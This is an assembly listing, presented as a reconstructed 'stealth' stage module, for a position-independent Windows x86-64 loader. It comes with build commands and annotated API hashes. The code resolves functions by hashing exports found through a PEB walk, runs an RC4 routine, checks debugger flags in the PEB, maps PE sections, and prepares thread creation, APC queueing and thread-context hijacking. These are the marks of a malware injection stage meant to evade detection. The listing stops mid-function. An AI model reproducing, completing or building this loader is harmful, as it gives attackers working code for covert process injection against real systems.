/*
 * stage_core_stealth_rtl_x64 - reconstructed position-independent x86-64 stage module
 * original record: 36_stage_core_stealth_rtl_x64.bin (15952 bytes)
 *
 * Build: clang --target=x86_64-unknown-linux-gnu -c this.S -o obj; llvm-objcopy -O binary --only-section=.text obj out.bin
 * Layout: all code is position-independent and follows the original linear layout;
 *         the final 32 bytes are a constant tail table (all 0xff / 0x00) preserved as .byte.
 * Entry:  offset 0x0
 * API resolution: no IAT/imports.  A PEB module walk (module-name hash at 0x1180)
 *         finds loaded DLLs; the export resolver at 0xfc0 resolves exports by the custom
 *         32-bit hash in the helper at 0x1cf0 (see inline API-hash comments).
 * Wait logic: RTL variant; no WaitForSingleObject call, returns to the caller after setup.
 * Encrypted data: none embedded as a ciphertext blob; string/fragment constants are built from
 *         immediates and annotated below.  Server-side RC4 wrapping is outside this module.
 */
.intel_syntax noprefix
.text
.globl _start

/* entry stub: stack alignment / argument shuffle, then jump to the module initializer */
.L0:
_start:
    push rcx   /* entry point (PIC) */
.L1:
    push rdx
.L2:
    push r8
.L4:
    push r9
.L6:
    mov rcx, r8
.L9:
    mov rdx, r9
.Lc:
    sub rsp, 0x10
.L10:
    call .L1d50
.L15:
    add rsp, 0x10
.L19:
    pop r9
.L1b:
    pop r8
.L1d:
    pop rdx
.L1e:
    pop rcx
.L1f:
    push rax
.L20:
    push r9
.L22:
    sub rsp, 0x10
.L26:
    call .L1d50
.L2b:
    add rsp, 0x10
.L2f:
    mov rcx, rax
.L32:
    pop r9
.L34:
    pop r8
.L36:
    sub rsp, 0x20
.L3a:
    call .L2440
.L3f:
    jmp short .L74
.L41:
    jmp short .L5e
.L43:
    jmp short .L68
.L45:
    jmp short .L74
.L47:
    jmp short .L80
.L49:
    jmp short .L8c
.L4b:
    jmp short .L68
.L4d:
    jmp short .L55
.L4f:
    jmp short .L55
.L51:
    jmp short .L55
.L53:
    jmp short .L68
.L55:
    mov r10, rcx
.L58:
    mov rax, r8
.L5b:
    jmp r9
.L5e:
    mov r10, rcx
.L61:
    mov rax, r9
.L64:
    jmp qword ptr [rsp + 0x28]
.L68:
    mov r10, rcx
.L6b:
    mov rax, qword ptr [rsp + 0x30]
.L70:
    jmp qword ptr [rsp + 0x38]
.L74:
    mov r10, rcx
.L77:
    mov rax, qword ptr [rsp + 0x38]
.L7c:
    jmp qword ptr [rsp + 0x40]
.L80:
    mov r10, rcx
.L83:
    mov rax, qword ptr [rsp + 0x50]
.L88:
    jmp qword ptr [rsp + 0x58]
.L8c:
    mov r10, rcx
.L8f:
    mov rax, qword ptr [rsp + 0x60]
.L94:
    jmp qword ptr [rsp + 0x68]
.L98:
    mov rax, qword ptr [rsp]
.L9c:
    ret
.L9d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.La0:
    sub rsp, qword ptr [rdx + 0x20]
.La4:
    mov r8, rsp
.La7:
    mov r9, qword ptr [rdx + 0x18]
.Lab:
    mov r10, qword ptr [rdx + 0x20]
.Laf:
    xor r11, r11
.Lb2:
    jmp .L1be
.Lb7:
    mov r10, qword ptr [rcx]
.Lba:
    mov rax, qword ptr [rcx + 8]
.Lbe:
    shl rax, 3
.Lc2:
    jmp .L1d4
.Lc7:
    mov rax, qword ptr [r13 + 0x10]
.Lcb:
    test rax, rax
.Lce:
    je short .Le8
.Ld0:
    cmp rax, 4
.Ld4:
    je short .L130
.Ld6:
    cmp rax, 1
.Lda:
    je short .Lfa
.Ldc:
    cmp rax, 3
.Le0:
    je short .L11e
.Le2:
    cmp rax, 2
.Le6:
    je short .L10c
.Le8:
    mov qword ptr [r13 + 0x10], rbx
.Lec:
    lea rbx, [rip]
.Lf3:
    sub rbx, -0x4f
.Lf7:
    jmp r10
.Lfa:
    mov qword ptr [r13 + 0x10], rbp
.Lfe:
    lea rbp, [rip]
.L105:
    sub rbp, -0x3d
.L109:
    jmp r10
.L10c:
    mov qword ptr [r13 + 0x10], rdi
.L110:
    lea rdi, [rip]
.L117:
    sub rdi, -0x2b
.L11b:
    jmp r10
.L11e:
    mov qword ptr [r13 + 0x10], rsi
.L122:
    lea rsi, [rip]
.L129:
    sub rsi, -0x19
.L12d:
    jmp r10
.L130:
    mov qword ptr [r13 + 0x10], r12
.L134:
    lea r12, [rip]
.L13b:
    sub r12, -7
.L13f:
    jmp r10
.L142:
    mov rcx, qword ptr [r13 + 8]
.L146:
    test rcx, rcx
.L149:
    je short .L16a
.L14b:
    cmp rcx, 2
.L14f:
    je short .L176
.L151:
    cmp rcx, 4
.L155:
    je short .L182
.L157:
    cmp rcx, 1
.L15b:
    je short .L170
.L15d:
    cmp rcx, 3
.L161:
    je short .L17c
.L163:
    mov rsp, qword ptr [r13]
.L167:
    pop r13
.L169:
    ret
.L16a:
    mov rbx, qword ptr [r13 + 0x10]
.L16e:
    jmp short .L163
.L170:
    mov rbp, qword ptr [r13 + 0x10]
.L174:
    jmp short .L163
.L176:
    mov rdi, qword ptr [r13 + 0x10]
.L17a:
    jmp short .L163
.L17c:
    mov rsi, qword ptr [r13 + 0x10]
.L180:
    jmp short .L163
.L182:
    mov r12, qword ptr [r13 + 0x10]
.L186:
    jmp short .L163
.L188:
    push r13
.L18a:
    mov r13, rdx
.L18d:
    mov qword ptr [rdx], rsp
.L190:
    sub rsp, 0x400
.L197:
    xor rax, rax
.L19a:
    push rax
.L19b:
    mov rax, qword ptr [rdx + 0x20]
.L19f:
    add rax, 0x10
.L1a3:
    and rax, 0xf
.L1a7:
    test rax, rax
.L1aa:
    je .La0
.L1b0:
    and rsp, 0xfffffffffffffff0
.L1b4:
    pop rax
.L1b5:
    xor rax, rax
.L1b8:
    push rax
.L1b9:
    jmp .La0
.L1be:
    cmp r11, r10
.L1c1:
    jge .Lb7
.L1c7:
    mov al, byte ptr [r9 + r11]
.L1cb:
    mov byte ptr [r8 + r11], al
.L1cf:
    inc r11
.L1d2:
    jmp short .L1be
.L1d4:
    mov r8, qword ptr [rcx + rax + 8]
.L1d9:
    mov qword ptr [rsp + rax], r8
.L1dd:
    sub rax, 8
.L1e1:
    jne short .L1d4
.L1e3:
    mov rdx, qword ptr [rcx + 0x18]
.L1e7:
    mov r8, qword ptr [rcx + 0x20]
.L1eb:
    mov r9, qword ptr [rcx + 0x28]
.L1ef:
    mov rcx, qword ptr [rcx + 0x10]
.L1f3:
    jmp .Lc7
.L1f8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L200:
    push rbp
.L201:
    xor eax, eax
.L203:
    mov rbp, rsp
.L206:
    push r13
.L208:
    mov r13, rdx
.L20b:
    push r12
.L20d:
    push rdi
.L20e:
    mov rdi, r9
.L211:
    push rsi
.L212:
    mov esi, r8d
.L215:
    push rbx
.L216:
    mov rbx, rcx
.L219:
    and rsp, 0xfffffffffffffff0
.L21d:
    sub rsp, 0x120
.L224:
    mov r9d, dword ptr [rbp + 0x30]
.L228:
    lea r12, [rsp + 0x20]
.L22d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L230:
    mov byte ptr [r12 + rax], al
.L234:
    add rax, 1
.L238:
    cmp rax, 0x100
.L23e:
    jne short .L230
.L240:
    mov r11, r12
.L243:
    xor r8d, r8d
.L246:
    xor r10d, r10d
.L249:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L250:
    mov eax, r10d
.L253:
    movzx ecx, byte ptr [r11]
.L257:
    add r10d, 1
.L25b:
    add r11, 1
.L25f:
    cdq
.L260:
    idiv r9d
.L263:
    movsxd rdx, edx
.L266:
    movzx eax, byte ptr [rdi + rdx]
.L26a:
    add eax, ecx
.L26c:
    add eax, r8d
.L26f:
    movzx r8d, al
.L273:
    movzx eax, al
.L276:
    add rax, r12
.L279:
    movzx edx, byte ptr [rax]
.L27c:
    mov byte ptr [r11 - 1], dl
.L280:
    mov byte ptr [rax], cl
.L282:
    cmp r10d, 0x100
.L289:
    jne short .L250
.L28b:
    mov r9d, esi
.L28e:
    mov r8, rbx
.L291:
    mov rdx, r13
.L294:
    mov rcx, r12
.L297:
    call .L2b0
.L29c:
    lea rsp, [rbp - 0x28]
.L2a0:
    pop rbx
.L2a1:
    pop rsi
.L2a2:
    pop rdi
.L2a3:
    pop r12
.L2a5:
    pop r13
.L2a7:
    pop rbp
.L2a8:
    ret
.L2a9:
    nop
.L2aa:
    nop
.L2ab:
    nop
.L2ac:
    nop
.L2ad:
    nop
.L2ae:
    nop
.L2af:
    nop
.L2b0:
    test r9d, r9d
.L2b3:
    je short .L320
.L2b5:
    push r14
.L2b7:
    xor r11d, r11d
.L2ba:
    push rdi
.L2bb:
    lea edi, [r9 - 1]
.L2bf:
    push rsi
.L2c0:
    xor esi, esi
.L2c2:
    push rbx
.L2c3:
    xor ebx, ebx
.L2c5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2c8:
    lea eax, [rsi + 1]
.L2cb:
    movzx esi, al
.L2ce:
    movzx eax, al
.L2d1:
    add rax, rcx
.L2d4:
    movzx r9d, byte ptr [rax]
.L2d8:
    lea r10d, [r9 + rbx]
.L2dc:
    movzx ebx, r10b
.L2e0:
    movzx r10d, r10b
.L2e4:
    add r10, rcx
.L2e7:
    movzx r14d, byte ptr [r10]
.L2eb:
    mov byte ptr [rax], r14b
.L2ee:
    mov byte ptr [r10], r9b
.L2f1:
    add r9b, byte ptr [rax]
.L2f4:
    movzx r9d, r9b
.L2f8:
    movzx eax, byte ptr [rcx + r9]
.L2fd:
    xor al, byte ptr [r8 + r11]
.L301:
    mov byte ptr [rdx + r11], al
.L305:
    mov rax, r11
.L308:
    add r11, 1
.L30c:
    cmp rax, rdi
.L30f:
    jne short .L2c8
.L311:
    pop rbx
.L312:
    pop rsi
.L313:
    pop rdi
.L314:
    pop r14
.L316:
    ret
.L317:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L320:
    ret
.L321:
    nop
.L322:
    nop
.L323:
    nop
.L324:
    nop
.L325:
    nop
.L326:
    nop
.L327:
    nop
.L328:
    nop
.L329:
    nop
.L32a:
    nop
.L32b:
    nop
.L32c:
    nop
.L32d:
    nop
.L32e:
    nop
.L32f:
    nop
.L330:
    push rbx
.L331:
    xor r9d, r9d
.L334:
    mov rbx, rdx
.L337:
    xor r11d, r11d
.L33a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L340:
    mov eax, r9d
.L343:
    movzx r10d, byte ptr [rcx + r9]
.L348:
    cdq
.L349:
    idiv r8d
.L34c:
    movsxd rdx, edx
.L34f:
    movzx eax, byte ptr [rbx + rdx]
.L353:
    add eax, r10d
.L356:
    add eax, r11d
.L359:
    movzx r11d, al
.L35d:
    movzx eax, al
.L360:
    add rax, rcx
.L363:
    movzx edx, byte ptr [rax]
.L366:
    mov byte ptr [rcx + r9], dl
.L36a:
    add r9, 1
.L36e:
    mov byte ptr [rax], r10b
.L371:
    cmp r9, 0x100
.L378:
    jne short .L340
.L37a:
    pop rbx
.L37b:
    ret
.L37c:
    nop
.L37d:
    nop
.L37e:
    nop
.L37f:
    nop
.L380:
    movsxd rax, dword ptr [rdx + 0x3c]
.L384:
    mov r8d, ecx
.L387:
    add rdx, rax
.L38a:
    movzx eax, word ptr [rdx + 0x14]
.L38e:
    lea rax, [rdx + rax + 0x18]
.L393:
    cmp dword ptr [rax + 0x14], ecx
.L396:
    ja short .L3cf
.L398:
    movzx edx, word ptr [rdx + 6]
.L39c:
    test dx, dx
.L39f:
    je short .L3cc
.L3a1:
    sub edx, 1
.L3a4:
    movzx edx, dx
.L3a7:
    lea rdx, [rdx + rdx*4]
.L3ab:
    lea r8, [rax + rdx*8 + 0x28]
.L3b0:
    mov edx, dword ptr [rax + 0xc]
.L3b3:
    cmp edx, ecx
.L3b5:
    ja short .L3c3
.L3b7:
    mov r9d, dword ptr [rax + 0x10]
.L3bb:
    add r9d, edx
.L3be:
    cmp r9d, ecx
.L3c1:
    ja short .L3d8
.L3c3:
    add rax, 0x28
.L3c7:
    cmp r8, rax
.L3ca:
    jne short .L3b0
.L3cc:
    xor r8d, r8d
.L3cf:
    mov eax, r8d
.L3d2:
    ret
.L3d3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3d8:
    mov r8d, dword ptr [rax + 0x14]
.L3dc:
    sub r8d, edx
.L3df:
    add r8d, ecx
.L3e2:
    mov eax, r8d
.L3e5:
    ret
.L3e6:
    nop
.L3e7:
    nop
.L3e8:
    nop
.L3e9:
    nop
.L3ea:
    nop
.L3eb:
    nop
.L3ec:
    nop
.L3ed:
    nop
.L3ee:
    nop
.L3ef:
    nop
.L3f0:
    push rbp
.L3f1:
    mov rbp, rsp
.L3f4:
    push r15
.L3f6:
    push r14
.L3f8:
    push r13
.L3fa:
    push r12
.L3fc:
    mov r12, rcx
.L3ff:
    push rdi
.L400:
    push rsi
.L401:
    mov rsi, rdx
.L404:
    mov edx, 0x140
.L409:
    push rbx
.L40a:
    and rsp, 0xfffffffffffffff0
.L40e:
    sub rsp, 0x110
.L415:
    mov rbx, qword ptr [rcx + 0x2f0]
.L41c:
    xor ecx, ecx
.L41e:
    mov qword ptr [rsp + 0x78], 0
.L427:
    mov qword ptr [rsp + 0x80], 0
.L433:
    movsxd rdi, dword ptr [rbx + 0x3c]
.L437:
    mov qword ptr [rsp + 0x88], 0
.L443:
    add rdi, rbx
.L446:
    mov eax, dword ptr [rdi + 0x50]
.L449:
    mov qword ptr [rsp + 0x90], rax
.L451:
    call .L1d50
.L456:
    lea rcx, [rsp + 0x78]
.L45b:
    lea r9, [rsp + 0x90]
.L463:
    mov r13, rax
.L466:
    mov rax, qword ptr [r12 + 0x2d8]
.L46e:
    lea r8, [rsp + 0x88]
.L476:
    mov qword ptr [r13 + 0x18], rax
.L47a:
    mov rax, qword ptr [r12]
.L47e:
    mov qword ptr [r13 + 0x128], rax
.L485:
    mov rax, qword ptr [r12 + 8]
.L48a:
    mov qword ptr [r13 + 0x130], rax
.L491:
    mov rax, qword ptr [r12 + 0x10]
.L496:
    mov qword ptr [r13 + 0x138], rax
.L49d:
    lea rax, [rsp + 0x80]
.L4a5:
    mov qword ptr [rsp + 0x28], r13
.L4aa:
    mov rdx, rax
.L4ad:
    mov qword ptr [rsp + 0x20], r12
.L4b2:
    mov qword ptr [rsp + 0x68], rax
.L4b7:
    call .L2da0
.L4bc:
    mov rcx, qword ptr [rsp + 0x80]
.L4c4:
    mov r8d, dword ptr [rdi + 0x54]
.L4c8:
    mov rdx, rbx
.L4cb:
    call .L2f70
.L4d0:
    movzx eax, word ptr [rdi + 0x14]
.L4d4:
    movzx ecx, word ptr [rdi + 6]
.L4d8:
    lea rax, [rdi + rax + 0x18]
.L4dd:
    test ecx, ecx
.L4df:
    je short .L51e
.L4e1:
    lea edx, [rcx - 1]
.L4e4:
    lea r15, [rax + 0x28]
.L4e8:
    lea rdx, [rdx + rdx*4]
.L4ec:
    lea r14, [r15 + rdx*8]
.L4f0:
    jmp short .L4fc
.L4f2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L4f8:
    add r15, 0x28
.L4fc:
    mov edx, dword ptr [rax + 0x14]
.L4ff:
    mov r8d, dword ptr [rax + 0x10]
.L503:
    mov ecx, dword ptr [rax + 0xc]
.L506:
    add rcx, qword ptr [rsp + 0x80]
.L50e:
    add rdx, rbx
.L511:
    call .L2f70
.L516:
    mov rax, r15
.L519:
    cmp r15, r14
.L51c:
    jne short .L4f8
.L51e:
    mov rdx, qword ptr [rsp + 0x68]
.L523:
    mov rcx, rdi
.L526:
    call .L17d0
.L52b:
    mov rdx, qword ptr [rsp + 0x80]
.L533:
    mov r14d, dword ptr [rdi + 0x28]
.L537:
    mov rcx, qword ptr [r12 + 0x300]
.L53f:
    lea rax, [r14 + rdx]
.L543:
    mov qword ptr [rsp + 0x60], rax
.L548:
    movsxd rax, dword ptr [rdx + 0x3c]
.L54c:
    add rax, rdx
.L54f:
    movzx edx, word ptr [rax + 0x14]
.L553:
    movzx ebx, word ptr [rax + 6]
.L557:
    lea r10, [rax + rdx + 0x18]
.L55c:
    mov rax, qword ptr [r12 + 0x2e0]
.L564:
    mov edx, 8
.L569:
    mov qword ptr [rsp + 0x68], r10
.L56e:
    mov qword ptr [r13], rax
.L572:
    mov rax, qword ptr [r12 + 0x2e8]
.L57a:
    mov qword ptr [r13 + 8], rax
.L57e:
    call .L1d50
.L583:
    mov edx, dword ptr [r12 + 0x218]
.L58b:
    mov r10, qword ptr [rsp + 0x68]
.L590:
    mov qword ptr [r13 + 0x10], rax
.L594:
    mov rax, qword ptr [r12 + 0x210]
.L59c:
    lea ecx, [rdx - 1]
.L59f:
    mov dword ptr [r13 + 0x80], edx
.L5a6:
    mov qword ptr [r13 + 0x78], rax
.L5aa:
    xor eax, eax
.L5ac:
    test edx, edx
.L5ae:
    jle short .L5cc
.L5b0:
    mov rdx, qword ptr [r12 + rax*8 + 0x220]
.L5b8:
    mov qword ptr [r13 + rax*8 + 0x88], rdx
.L5c0:
    mov rdx, rax
.L5c3:
    add rax, 1
.L5c7:
    cmp rcx, rdx
.L5ca:
    jne short .L5b0
.L5cc:
    mov rax, qword ptr [rsp + 0x90]
.L5d4:
    mov rdx, qword ptr [rsp + 0x80]
.L5dc:
    mov qword ptr [r13 + 0x30], r10
.L5e0:
    mov dword ptr [r13 + 0x38], ebx
.L5e4:
    mov qword ptr [r13 + 0x28], rax
.L5e8:
    mov rax, qword ptr gs:[0x60]
.L5f1:
    mov rax, qword ptr [rax + 0xbc]
.L5f8:
    mov qword ptr [r13 + 0x20], rdx
.L5fc:
    and eax, 0x70
.L5ff:
    cmp al, 0x70
.L601:
    je .L9d1
.L607:
    lea eax, [rbx - 1]
.L60a:
    test ebx, ebx
.L60c:
    je .L6d0
.L612:
    lea rbx, [r10 + 0x28]
.L616:
    lea rax, [rax + rax*4]
.L61a:
    lea rax, [rbx + rax*8]
.L61e:
    lea r15, [rsp + 0xa0]
.L626:
    mov qword ptr [rsp + 0x68], rax
.L62b:
    lea r14, [rsp + 0x98]
.L633:
    lea rdi, [rsp + 0x74]
.L638:
    jmp short .L678
.L63a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L640:
    mov eax, dword ptr [rsp + 0x74]
.L644:
    mov qword ptr [rsp + 0x28], rdi
.L649:
    mov r9, r15
.L64c:
    mov r8, r14
.L64f:
    mov rcx, r12
.L652:
    mov dword ptr [rsp + 0x20], eax
.L656:
    mov rdx, 0xffffffffffffffff
.L65d:
    call .L39e0
.L662:
    mov r10, rbx
.L665:
    cmp rbx, qword ptr [rsp + 0x68]
.L66a:
    je short .L6d0
.L66c:
    mov rdx, qword ptr [rsp + 0x80]
.L674:
    add rbx, 0x28
.L678:
    mov eax, dword ptr [r10 + 0xc]
.L67c:
    mov dword ptr [rsp + 0x74], 0
.L684:
    add rax, rdx
.L687:
    mov qword ptr [rsp + 0x98], rax
.L68f:
    mov eax, dword ptr [r10 + 8]
.L693:
    mov qword ptr [rsp + 0xa0], rax
.L69b:
    mov eax, dword ptr [r10 + 0x24]
.L69f:
    test eax, 0x40000000
.L6a4:
    je short .L6b1
.L6a6:
    cdq
.L6a7:
    and edx, 2
.L6aa:
    add edx, 2
.L6ad:
    mov dword ptr [rsp + 0x74], edx
.L6b1:
    and eax, 0x60000000
.L6b6:
    cmp eax, 0x60000000
.L6bb:
    jne short .L640
.L6bd:
    mov dword ptr [rsp + 0x74], 0x20
.L6c5:
    mov eax, 0x20
.L6ca:
    jmp .L644
.L6cf:
    nop
.L6d0:
    mov rax, qword ptr gs:[0x30]
.L6d9:
    mov rax, qword ptr [rax + 0x60]
.L6dd:
    mov r8, qword ptr [r12 + 0x2f0]
.L6e5:
    xor edx, edx
.L6e7:
    mov rcx, qword ptr [rax + 0x30]
.L6eb:
    call qword ptr [r12 + 0xc8]
.L6f3:
    movzx r9d, word ptr [r12 + 0x180]
.L6fc:
    test r9w, r9w
.L700:
    jne .L9f8
.L706:
    xor r8d, r8d
.L709:
    xor edx, edx
.L70b:
    mov rcx, 0xffffffffffffffff
.L712:
    call qword ptr [r12 + 0x178]
.L71a:
    mov rax, qword ptr [r13 + 0x48]
.L71e:
    test rax, rax
.L721:
    je .L84f
.L727:
    cmp qword ptr [r12 + 0xb8], 0
.L730:
    je .L84f
.L736:
    mov r15, qword ptr [r13 + 0x60]
.L73a:
    movsxd rdx, dword ptr [rax + 0x3c]
.L73e:
    xor ecx, ecx
.L740:
    shr r15, 4
.L744:
    mov ebx, dword ptr [rax + rdx + 0x50]
.L748:
    mov edx, r15d
.L74b:
    shl edx, 4
.L74e:
    add ebx, 0xfff
.L754:
    call .L1d50
.L759:
    and ebx, 0xfffff000
.L75f:
    mov rdi, rax
.L762:
    test r15, r15
.L765:
    je short .L799
.L767:
    mov rcx, qword ptr [r13 + 0x68]
.L76b:
    mov r8, r15
.L76e:
    shl r8, 4
.L772:
    add r8, rax
.L775:
    sub rcx, rax
.L778:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L780:
    lea rdx, [rcx + rax]
.L784:
    mov qword ptr [rax + 8], 1
.L78c:
    add rax, 0x10
.L790:
    mov qword ptr [rax - 0x10], rdx
.L794:
    cmp rax, r8
.L797:
    jne short .L780
.L799:
    mov rax, qword ptr [r12 + 0xb8]
.L7a1:
    lea rdx, [rsp + 0xa0]
.L7a9:
    lea r8, [rsp + 0x98]
.L7b1:
    mov rcx, r12
.L7b4:
    mov dword ptr [rsp + 0x98], 0
.L7bf:
    mov qword ptr [rsp + 0xa0], rax
.L7c7:
    mov rax, qword ptr [r13 + 0x48]
.L7cb:
    mov qword ptr [rsp + 0xa8], 5
.L7d7:
    mov qword ptr [rsp + 0xb0], 0xffffffffffffffff
.L7e3:
    mov qword ptr [rsp + 0xb8], rax
.L7eb:
    mov qword ptr [rsp + 0xc0], rbx
.L7f3:
    mov qword ptr [rsp + 0xc8], r15
.L7fb:
    mov qword ptr [rsp + 0xd0], rdi
.L803:
    call .L1ec0
.L808:
    mov eax, dword ptr [rsp + 0x98]
.L80f:
    test eax, eax
.L811:
    jne short .L831
.L813:
    mov rdx, qword ptr [r13 + 0x48]
.L817:
    mov r9d, r15d
.L81a:
    mov r8, rbx
.L81d:
    mov qword ptr [rsp + 0x20], rdi
.L822:
    mov rcx, 0xffffffffffffffff
.L829:
    call qword ptr [r12 + 0xb8]
.L831:
    mov rax, qword ptr gs:[0x30]
.L83a:
    mov rax, qword ptr [rax + 0x60]
.L83e:
    mov r8, rdi
.L841:
    xor edx, edx
.L843:
    mov rcx, qword ptr [rax + 0x30]
.L847:
    call qword ptr [r12 + 0xc8]
.L84f:
    mov r8, qword ptr [r12]
.L853:
    mov edx, 0x7d7f8ad8   /* API hash 0x7d7f8ad8 -> RtlInitializeResource */
.L858:
    mov rcx, r12
.L85b:
    call .Lfc0
.L860:
    cmp dword ptr [rsi + 0x18], 2
.L864:
    mov qword ptr [r13 + 0x70], rax
.L868:
    je .L9e8
.L86e:
    mov r8, qword ptr [r12]
.L872:
    mov edx, 0xd91c3f58   /* API hash 0xd91c3f58 -> NtCreateThreadEx */
.L877:
    mov rcx, r12
.L87a:
    call .Lfc0
.L87f:
    mov r8d, 1
.L885:
    xor edx, edx
.L887:
    mov qword ptr [r12 + 0x100], rax
.L88f:
    mov rcx, rax
.L892:
    call .L1870
.L897:
    mov rcx, qword ptr [r12 + 0x100]
.L89f:
    mov word ptr [r12 + 0x108], ax
.L8a8:
    call .L14a0
.L8ad:
    mov r8, qword ptr [r12]
.L8b1:
    mov edx, 0x5b702c37   /* API hash 0x5b702c37 -> NtAlertResumeThread; literal "7,p[" */
.L8b6:
    mov rcx, r12
.L8b9:
    mov qword ptr [r12 + 0x110], rax
.L8c1:
    call .Lfc0
.L8c6:
    xor edx, edx
.L8c8:
    mov r8d, 1
.L8ce:
    mov qword ptr [r12 + 0x130], rax
.L8d6:
    mov rcx, rax
.L8d9:
    call .L1870
.L8de:
    mov rcx, qword ptr [r12 + 0x130]
.L8e6:
    mov word ptr [r12 + 0x138], ax
.L8ef:
    call .L14a0
.L8f4:
    mov rdx, qword ptr [rsi + 0x24]
.L8f8:
    mov qword ptr [r12 + 0x140], rax
.L900:
    test rdx, rdx
.L903:
    je .Lab0
.L909:
    mov ecx, dword ptr [rsi + 0x20]
.L90c:
    test ecx, ecx
.L90e:
    je short .L931
.L910:
    xor eax, eax
.L912:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L918:
    xor byte ptr [rdx + rax], cl
.L91b:
    mov ecx, dword ptr [rsi + 0x20]
.L91e:
    add rax, 1
.L922:
    mov rdx, qword ptr [rsi + 0x24]
.L926:
    cmp ecx, eax
.L928:
    ja short .L918
.L92a:
    xor ecx, ecx
.L92c:
    test rdx, rdx
.L92f:
    je short .L93c
.L931:
    mov rcx, r12
.L934:
    call .Lcf0
.L939:
    mov rcx, rax
.L93c:
    mov eax, dword ptr [rsi + 0x1c]
.L93f:
    add rax, rcx
.L942:
    mov qword ptr [r13 + 0x70], rax
.L946:
    mov qword ptr [rsp + 0x58], 0
.L94f:
    xor r9d, r9d
.L952:
    mov rcx, r12
.L955:
    lea rdx, [rsp + 0xa0]
.L95d:
    mov qword ptr [rsp + 0x50], 0x20000
.L966:
    mov r8d, 0x1f03ff
.L96c:
    mov qword ptr [rsp + 0x48], 0x20000
.L975:
    mov qword ptr [rsp + 0x40], 0
.L97e:
    mov dword ptr [rsp + 0x38], 1
.L986:
    mov qword ptr [rsp + 0x30], r13
.L98b:
    mov qword ptr [rsp + 0x28], rax
.L990:
    mov qword ptr [rsp + 0x20], 0xffffffffffffffff
.L999:
    mov qword ptr [rsp + 0xa0], 0
.L9a5:
    call .L36b0
.L9aa:
    test eax, eax
.L9ac:
    jne short .L9d1
.L9ae:
    mov eax, dword ptr [rsi + 0x18]
.L9b1:
    test eax, eax
.L9b3:
    je short .La1b
.L9b5:
    cmp eax, 1
.L9b8:
    je .Lab9
.L9be:
    mov rdx, qword ptr [rsp + 0xa0]
.L9c6:
    xor r8d, r8d
.L9c9:
    mov rcx, r12
.L9cc:
    call .L3510
.L9d1:
    lea rsp, [rbp - 0x38]
.L9d5:
    pop rbx
.L9d6:
    pop rsi
.L9d7:
    pop rdi
.L9d8:
    pop r12
.L9da:
    pop r13
.L9dc:
    pop r14
.L9de:
    pop r15
.L9e0:
    pop rbp
.L9e1:
    ret
.L9e2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L9e8:
    mov rax, qword ptr [rsp + 0x60]
.L9ed:
    mov rcx, r13
.L9f0:
    call rax
.L9f2:
    jmp short .L9d1
.L9f4:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L9f8:
    mov rax, qword ptr [r12 + 0x188]
.La00:
    xor r8d, r8d
.La03:
    xor edx, edx
.La05:
    mov rcx, 0xffffffffffffffff
.La0c:
    mov qword ptr [rsp + 0x20], rax
.La11:
    call .L41
.La16:
    jmp .L71a
.La1b:
    mov r8, qword ptr [r12 + 8]
.La20:
    mov rcx, r12
.La23:
    mov edx, 0xede63211   /* API hash 0xede63211 -> QueueUserAPC */
.La28:
    call .Lfc0
.La2d:
    mov r8, qword ptr [r12]
.La31:
    mov rcx, r12
.La34:
    mov edx, 0xc80d1dce   /* API hash 0xc80d1dce -> NtQueueApcThread */
.La39:
    mov qword ptr [r12 + 0x80], rax
.La41:
    call .Lfc0
.La46:
    xor edx, edx
.La48:
    mov r8d, 1
.La4e:
    mov qword ptr [r12 + 0x118], rax
.La56:
    mov rcx, rax
.La59:
    call .L1870
.La5e:
    mov rcx, qword ptr [r12 + 0x118]
.La66:
    mov word ptr [r12 + 0x120], ax
.La6f:
    call .L14a0
.La74:
    mov r8, qword ptr [rsp + 0x60]
.La79:
    mov r9, r13
.La7c:
    mov rcx, r12
.La7f:
    mov qword ptr [r12 + 0x128], rax
.La87:
    mov rdx, qword ptr [rsp + 0xa0]
.La8f:
    mov dword ptr [rsp + 0x28], 0
.La97:
    mov qword ptr [rsp + 0x20], 0
.Laa0:
    call .L3b40
.Laa5:
    jmp .L9be
.Laaa:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.Lab0:
    mov rax, qword ptr [r13 + 0x70]
.Lab4:
    jmp .L946
.Lab9:
    mov r8, qword ptr [r12]
.Labd:
    mov rcx, r12
.Lac0:
    mov edx, 0x5056e39f   /* API hash 0x5056e39f -> NtGetContextThread */
.Lac5:
    call .Lfc0
.Laca:
    xor edx, edx
.Lacc:
    mov r8d, 1
.Lad2:
    mov qword ptr [r12 + 0x1c0], rax
.Lada:
    mov rcx, rax
.Ladd:
    call .L1870
.Lae2:
    mov rcx, qword ptr [r12 + 0x1c0]
.Laea:
    mov word ptr [r12 + 0x1c8], ax
.Laf3:
    call .L14a0
.Laf8:
    mov r8, qword ptr [r12]
.Lafc:
    mov rcx, r12
.Laff:
    mov edx, 0xd3f495eb   /* API hash 0xd3f495eb -> NtSetContextThread */
.Lb04:
    mov qword ptr [r12 + 0x1d0], rax
.Lb0c:
    call .Lfc0
.Lb11:
    xor edx, edx
.Lb13:
    mov r8d, 1
.Lb19:
    mov qword ptr [r12 + 0x1d8], rax
.Lb21:
    mov rcx, rax
.Lb24:
    call .L1870
.Lb29:
